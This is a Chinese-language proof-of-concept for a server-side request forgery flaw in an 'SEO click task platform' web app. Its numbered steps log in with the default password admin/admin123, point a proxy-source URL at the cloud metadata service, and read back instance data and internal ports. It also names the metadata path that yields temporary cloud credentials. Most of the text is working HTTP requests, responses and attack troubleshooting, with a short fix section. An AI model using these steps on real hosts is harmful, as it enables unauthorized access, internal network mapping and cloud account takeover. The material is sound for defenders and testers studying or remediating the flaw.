# 「SEO 点击任务平台」(SeoTool.Web) 代理源测试接口回显型 SSRF

## 前置条件
1. 目标主机该站点可达（本例为**非标端口 110/TCP**，IIS 10.0 反代 ASP.NET Core，页面标题「SEO 点击任务平台」）。
2. 已取得 `role=0` 的管理员 Bearer token。该产品默认口令 `admin / admin123` 且 `mustChangePassword=false`，
   可直接登录（详见同族条目 `seotool-web-seo-click-task-admin123-default-creds-admin-toke`）。
3. 后台接口前缀 `/api/admin/`，本漏洞在「免费代理源」模块：
   - `POST /api/admin/proxysources/free`   新增/更新代理源（可写 `apiUrl`）
   - `POST /api/admin/proxysources/free/{id}/test` 由服务器发起 GET 并回显响应片段

## 指纹
```bash
nmap -sV -p110 <HOST>            # Microsoft-IIS/10.0
curl -s --noproxy '*' -o /dev/null -w '%{http_code} %{content_type}\n' http://<HOST>:110/
```
80/443 上可能完全是另一套应用，本漏洞必须显式打到 `:110`。

## 步骤 1 取得管理员 token
```http
POST /api/auth/login HTTP/1.1
Host: <HOST>:110
Content-Type: application/json

{"username":"admin","password":"admin123"}
```
命中回显：
```json
{"token":"<REDACTED>","mustChangePassword":false,
 "user":{"id":100000,"username":"admin","role":0}}
```
判据：`role=0` 即管理员。阴性对照请用另一组口令，见上文默认口令条目（该接口有失败计数，别跑字典）。

## 步骤 2 写入任意 apiUrl
```http
POST /api/admin/proxysources/free HTTP/1.1
Host: <HOST>:110
Authorization: Bearer <TOKEN>
Content-Type: application/json

{"name":"f1","apiUrl":"http://169.254.0.23/latest/meta-data/","parseRule":1,"status":true}
```
命中回显：
```json
{"message":"已添加","id":1}
```
说明：不带 `id` 是新增；带上已存在的 `id` 是覆盖，可反复改写同一个代理源，
不用每次新建。`status:true` 才能被 test 触发。

## 步骤 3 触发并读回显（核心证据）
```http
POST /api/admin/proxysources/free/1/test HTTP/1.1
Host: <HOST>:110
Authorization: Bearer <TOKEN>
Content-Type: application/json

{}
```
云元数据根目录命中回显（preview 约 200 字节）：
```json
{"success":true,
 "message":"连通成功，返回内容约 0 行疑似 IP:Port",
 "preview":"app-id\ninstance-id\nlocal-ipv4\nmac\npublic-ipv4\nuuid\ninstance-name\nhostname\nplacement/\npayment/\nnetwork/\nvolumes/\ninstance/\nntp/\nrdma-subnet"}
```

## 步骤 4 确认出口在目标主机自身（排除误报）
把 `apiUrl` 改为元数据内网 IP 项，再 test：
```http
POST /api/admin/proxysources/free/1/test ... {}

→ 200 {"success":true,"preview":"10.1.0.13"}
```
`10.1.0.13` 与后台 `/api/admin/workers` 里 `nodeKey` 前缀 `10_1_0_13-...` 一致，
说明请求确实从目标主机（服务器侧）发出，不是执行机自己访问。

## 步骤 5 内网与端口测绘（同一原语）
| apiUrl | 回显 | 判据 |
|---|---|---|
| `http://127.0.0.1:110/` | 本站首页 HTML | 本机 Web 可达 |
| `http://169.254.0.23/latest/meta-data/local-ipv4` | `10.1.0.13` | 云主机内网 IP |
| `http://169.254.0.23/latest/meta-data/instance-id` | `ins-xxxx` | 实例 id |
| `http://169.254.0.23/latest/meta-data/placement/region` | `ap-guangzhou` | 地域 |
| `http://127.0.0.1:3306/` | `Received an invalid status line: 'N\0\0\0'` | MySQL 握手 → 端口开放 |
| `http://127.0.0.1:5985/` `:47001` | 对应 HTTP 响应/错误 | WinRM 监听 |
| `http://127.0.0.1:8888/` | HTTP 响应 | 其他业务监听 |
| `file:///C:/Windows/win.ini` | `Unable to cast object of type 'System.Net.FileWebRequest' to type 'System.Net.HttpWebRequest'` | 仅 HTTP(S)，无本地文件读取 |

非 HTTP 端口不会静默失败：.NET 的异常文本会以 preview/message 回显，
这本身就是「端口开放 + 对面在说话」的判据（端口关闭/超时则 preview 为空）。

## 影响
- 管理员可把任意 URL 交给服务端访问并读回响应头部，等于获得一个「带回显的内网 HTTP 客户端」。
- 读取云厂商元数据可拿到内网 IP、实例 id、地域、主机名、挂载卷信息；若实例绑定 CAM 角色，
  继续取 `.../meta-data/cam/security-credentials/` 即可拿到临时凭据 → 云资源接管
  （本例未绑定 CAM 角色，只拿到实例元信息）。
- 结合同主机的默认口令，外部攻击者无需任何前置入侵即可从公网侧测绘该主机内网面。

## 修复建议
- 代理源 `apiUrl` 强制白名单（协议 + 域名/IP 段），服务端解析后二次校验目标 IP，拒绝
  127.0.0.0/8、169.254.0.0/16、10/172.16/192.168 等内网段与云元数据地址。
- 关闭 test 接口的响应体回显，只返回状态码/耗时。
- 修改默认口令并强制首登改密；管理端口不对公网开放。

## 失败排查
| 现象 | 原因 |
|---|---|
| 连接超时/空回显 | 本机代理劫持 → 加 `--noproxy '*'` |
| 404 或返回到别的站点 | 端口写成 80/443；必须显式 `:110` |
| add 返回 401/403 | token 非管理员（role≠0）或已过期 |
| test 返回 success=false | 代理源 `status` 为 false，或 id 不存在 |
| preview 为空但 success=true | 目标返回 0 字节，或返回体被整体截断；换更短的子路径（逐一取元数据项） |
| `FileWebRequest` 转换异常 | 协议不是 http/https；本接口不支持 file://、gopher:// |